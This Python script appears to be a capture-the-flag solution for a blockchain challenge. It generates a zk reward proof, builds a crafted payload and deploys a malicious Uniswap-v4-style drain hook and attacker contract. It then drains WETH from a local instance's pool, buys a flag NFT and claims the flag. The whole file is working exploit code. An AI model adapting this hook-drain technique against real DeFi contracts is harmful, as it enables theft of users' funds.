from __future__ import annotations

import json
import os
import shutil
import subprocess
import time
import urllib.request
from decimal import Decimal, getcontext
from pathlib import Path

from eth_abi.abi import decode as abi_decode
from eth_abi.abi import encode as abi_encode
from eth_account import Account
from eth_account.messages import encode_defunct
from eth_account.signers.local import LocalAccount
from eth_hash.auto import keccak
from eth_utils.address import to_checksum_address

GATE = os.environ.get("GATE", "http://127.0.0.1:8080").rstrip("/")
RPC = GATE + "/rpc"
ROOT = Path("attachments")
PROOF_DIR = Path("proof")

MODS = 0x6F
HOOK_BITS = 0xCC
TOKEN_RESERVE = 110 * 10**18
ATTACK_WETH = 2 * 10**16
# 0x6F 对应的一组可行链路倍率。
PLAN_6F = [
    0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 0, 0, 0, 1,
    0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    0, 0, 0, 0, 0, 0, 0, 0, 0,
]

ATTACK_SOURCE_PATH = Path("V4Attack.sol")


def get_json(path: str) -> dict:
    """读取实例 JSON 接口。"""
    with urllib.request.urlopen(GATE + path, timeout=30) as response:
        return json.load(response)


def get_bytes(path: str) -> bytes:
    """读取 proof 所需的 wasm/zkey。"""
    with urllib.request.urlopen(GATE + path, timeout=120) as response:
        return response.read()


def post_json(path: str, payload: dict) -> dict:
    request = urllib.request.Request(
        GATE + path,
        json.dumps(payload).encode(),
        {"content-type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        return json.load(response)


def rpc(method: str, params: list):
    """发送 JSON-RPC 请求。"""
    request = urllib.request.Request(
        RPC,
        json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
        {"content-type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        payload = json.load(response)
    return payload.get("result")


def encode_call(signature: str, types=(), args=()):
    return keccak(signature.encode())[:4] + abi_encode(list(types), list(args))


def call_contract(to: str, signature: str, types=(), args=(), output_types=()):
    data = encode_call(signature, types, args)
    raw = rpc("eth_call", [{"to": to, "data": "0x" + data.hex()}, "latest"])
    if not output_types:
        return raw
    return abi_decode(list(output_types), bytes.fromhex(raw[2:]))


def balance(token: str, owner: str) -> int:
    return call_contract(
        token, "balanceOf(address)", ["address"], [owner], ["uint256"]
    )[0]


def wait_receipt(tx_hash: str) -> dict:
    while True:
        receipt = rpc("eth_getTransactionReceipt", [tx_hash])
        if receipt is not None:
            return receipt
        time.sleep(0.1)


def send(to: str | None, data: bytes, account: LocalAccount, value: int = 0) -> dict:
    """签名并发送一笔 legacy 交易。"""
    unsigned = {
        "value": value,
        "data": "0x" + data.hex(),
        "nonce": int(rpc("eth_getTransactionCount", [account.address, "pending"]), 16),
        "gasPrice": int(rpc("eth_gasPrice", []), 16),
        "chainId": int(rpc("eth_chainId", []), 16),
    }
    estimate = {"from": account.address, "value": hex(value), "data": unsigned["data"]}
    if to is not None:
        to = to_checksum_address(to)
        unsigned["to"] = to
        estimate["to"] = to
    unsigned["gas"] = int(rpc("eth_estimateGas", [estimate]), 16) * 13 // 10
    signed = account.sign_transaction(unsigned)
    raw = signed.raw_transaction
    if isinstance(raw, bytes):
        raw = "0x" + raw.hex()
    return wait_receipt(rpc("eth_sendRawTransaction", [raw]))


def send_call(
    to: str,
    signature: str,
    account: LocalAccount,
    types=(),
    args=(),
) -> dict:
    return send(to, encode_call(signature, types, args), account)


def artifact(relative: str) -> dict:
    path = ROOT / "out" / f"{relative}.json"
    return json.loads(path.read_text(encoding="utf-8"))


def deploy(relative: str, account: LocalAccount, types=(), args=()) -> str:
    """从 Foundry artifact 部署合约。"""
    info = artifact(relative)
    code = bytes.fromhex(info["bytecode"]["object"][2:])
    if types:
        code += abi_encode(list(types), list(args))
    return send(None, code, account)["contractAddress"]


def sqrt_price_x96(tick: int) -> int:
    getcontext().prec = 120
    root = (Decimal("1.0001") ** tick).sqrt()
    return int(root * (Decimal(2) ** 96))


def mine_hook_salt(deployer: str, init_code: bytes) -> tuple[bytes, str]:
    """搜索 hook 地址所需的 CREATE2 salt。"""
    init_hash = keccak(init_code)
    prefix = b"\xff" + bytes.fromhex(deployer[2:])
    salt = 0
    while True:
        salt_bytes = salt.to_bytes(32, "big")
        address = keccak(prefix + salt_bytes + init_hash)[12:]
        if int.from_bytes(address, "big") & 0x3FFF == HOOK_BITS:
            return salt_bytes, "0x" + address.hex()
        salt += 1


def snarkjs_command() -> list[str]:
    if os.environ.get("SNARKJS"):
        return [os.environ["SNARKJS"]]
    found = shutil.which("snarkjs")
    if found:
        return [found]
    return ["npx", "--yes", "snarkjs"]


def run_snark(*args: str) -> str:
    process = subprocess.run(
        [*snarkjs_command(), *args],
        capture_output=True,
        text=True,
        check=True,
    )
    return process.stdout.strip()


def reward_proof(player_id: int):
    """使用实例的 wasm/zkey 生成 reward proof。"""
    PROOF_DIR.mkdir(exist_ok=True)
    wasm = PROOF_DIR / "reward.wasm"
    zkey = PROOF_DIR / "reward_final.zkey"
    input_path = PROOF_DIR / "input.json"
    proof_path = PROOF_DIR / "proof.json"
    public_path = PROOF_DIR / "public.json"
    calldata_path = PROOF_DIR / "calldata.txt"

    wasm.write_bytes(get_bytes("/zk/reward.wasm"))
    zkey.write_bytes(get_bytes("/zk/reward_final.zkey"))
    input_path.write_text(
        json.dumps({
            "l": [str(value) for value in PLAN_6F],
            "mods": str(MODS),
            "playerId": str(player_id),
        }),
        encoding="utf-8",
    )

    run_snark(
        "groth16", "fullprove",
        str(input_path), str(wasm), str(zkey),
        str(proof_path), str(public_path),
    )
    calldata = run_snark(
        "zkey", "export", "soliditycalldata",
        str(public_path), str(proof_path),
    )
    calldata_path.write_text(calldata, encoding="utf-8")

    a, b, c, signals = json.loads("[" + calldata + "]")
    return (
        [int(value, 0) for value in a],
        [[int(value, 0) for value in row] for row in b],
        [int(value, 0) for value in c],
        [int(value, 0) for value in signals],
    )


def build_payload(mods: int, player_id: int, cycle: int) -> bytes:
    """构造 produce() 使用的 NX 载荷。"""
    header = (
        b"NX"
        + bytes([3, 1, 0, 3, 0, 0])
        + int(player_id).to_bytes(8, "big")
        + int(cycle).to_bytes(4, "little")
        + int(mods).to_bytes(4, "big")
    )
    mods_tlv = bytes([0x01, 1, mods])
    settle_tlv = bytes([0x02, 1, 0])
    pad_len = 24
    pad = bytes([0x04, pad_len]) + bytes(pad_len)
    body = header + mods_tlv + settle_tlv + pad
    return body + keccak(body)[:4]


def main() -> None:
    # 读取配置并构造玩家账户。
    config = get_json("/config.json")
    private_key = os.environ.get("PLAYER_PRIVATE_KEY") or config["playerPrivateKey"]
    account: LocalAccount = Account().from_key(private_key)

    def tx(to, signature, types=(), args=()):
        return send_call(to, signature, account, types, args)

    def deploy_tx(relative, types=(), args=()):
        return deploy(relative, account, types, args)

    player = config["playerAddress"]
    player_id = int(config["playerId"])
    token = config["token"]
    weth = config["weth"]
    manager = config["poolManager"]
    game = config["game"]
    driver = config["phaseDriver"]
    bot = config["playerBot"]
    vault = config["flagVault"]
    flag_price = int(config["flagPrice"])
    initial_tick = int(config["initialTick"])
    print("玩家地址:", player)
    print("PoolManager:", manager)

    # 进入生产阶段并提交 reward proof。
    tx(game, "setMods(uint8)", ["uint8"], [MODS])
    tx(driver, "advance()")
    cycle = call_contract(game, "cycleId()", output_types=["uint64"])[0]

    print("正在生成 reward proof")
    a, b, c, signals = reward_proof(player_id)
    payload = build_payload(MODS, player_id, cycle)
    tx(
        game,
        "produce(bytes,uint256[2],uint256[2][2],uint256[2],uint256[8])",
        ["bytes", "uint256[2]", "uint256[2][2]", "uint256[2]", "uint256[8]"],
        [payload, a, b, c, signals],
    )
    tx(driver, "advance()")

    # 卖出大部分产物，为恶意池准备 token 和 WETH。
    minted = balance(token, player)
    sell_amount = minted - TOKEN_RESERVE
    print("已铸造产物:", minted)
    print("准备卖出:", sell_amount)

    tx(
        token, "approve(address,uint256)",
        ["address", "uint256"], [bot, sell_amount],
    )
    tx(
        bot, "deposit(address,uint256)",
        ["address", "uint256"], [token, sell_amount],
    )
    tx(
        bot, "sell(uint256,uint256)",
        ["uint256", "uint256"], [sell_amount, 0],
    )
    tx(bot, "withdraw(address)", ["address"], [weth])
    print("卖出后 WETH:", balance(weth, player))

    # 将攻击合约放入附件工程并编译。
    print("正在编译攻击合约")
    attack_dir = ROOT / "contract" / "src" / "solve"
    attack_dir.mkdir(parents=True, exist_ok=True)
    shutil.copyfile(ATTACK_SOURCE_PATH, attack_dir / "V4Attack.sol")

    subprocess.run(
        ["forge", "build", "--offline"],
        cwd=ROOT,
        capture_output=True,
        text=True,
        check=True,
    )

    drain_info = artifact("V4Attack.sol/DrainHookV4")
    hook_init = (
        bytes.fromhex(drain_info["bytecode"]["object"][2:])
        + abi_encode(["address", "address", "address"], [manager, player, weth])
    )

    # 部署 Create2Deployer，并挖出低 14 位为 0xCC 的 hook。
    create2 = deploy_tx(
        "Create2Deployer.sol/Create2Deployer",
    )
    salt, hook = mine_hook_salt(create2, hook_init)
    print("恶意 hook 地址:", hook)
    tx(
        create2, "deploy(bytes,bytes32)",
        ["bytes", "bytes32"], [hook_init, salt],
    )

    # 部署攻击合约。
    attacker = deploy_tx(
        "V4Attack.sol/V4Attacker",
        ["address", "address", "address", "address", "uint160", "address"],
        [
            manager, player, token, weth,
            sqrt_price_x96(initial_tick),
            hook,
        ],
    )
    print("攻击合约地址:", attacker)

    tx(
        token, "transfer(address,uint256)",
        ["address", "uint256"], [attacker, TOKEN_RESERVE],
    )
    tx(
        weth, "transfer(address,uint256)",
        ["address", "uint256"], [attacker, ATTACK_WETH],
    )

    # 发起攻击并计算本次 WETH 增量。
    before = balance(weth, player)
    tx(attacker, "attack()")
    after = balance(weth, player)
    drained = after - before
    print("本次抽取 WETH:", drained)

    # 使用获得的 WETH 购买 FlagNFT。
    tx(
        weth, "approve(address,uint256)",
        ["address", "uint256"], [vault, flag_price],
    )
    tx(vault, "buyFlag()")
    print("已购买 FlagNFT")
    tx(driver, "advance()")
    tx(game, "settle()")
    profit = call_contract(game, "profitWeth()", output_types=["uint256"])[0]
    print("记录利润:", profit)

    # 对 nonce message 签名并领取 flag。
    print("正在请求 flag")
    nonce = get_json("/nonce")
    signature = account.sign_message(encode_defunct(text=nonce["message"])).signature
    if isinstance(signature, bytes):
        signature = "0x" + signature.hex()
    elif not signature.startswith("0x"):
        signature = "0x" + signature

    result = post_json(
        "/flag",
        {
            "playerId": player_id,
            "nonce": nonce["nonce"],
            "signature": signature,
        },
    )
    print(json.dumps(result, ensure_ascii=False, indent=2))


if __name__ == "__main__":
    main()
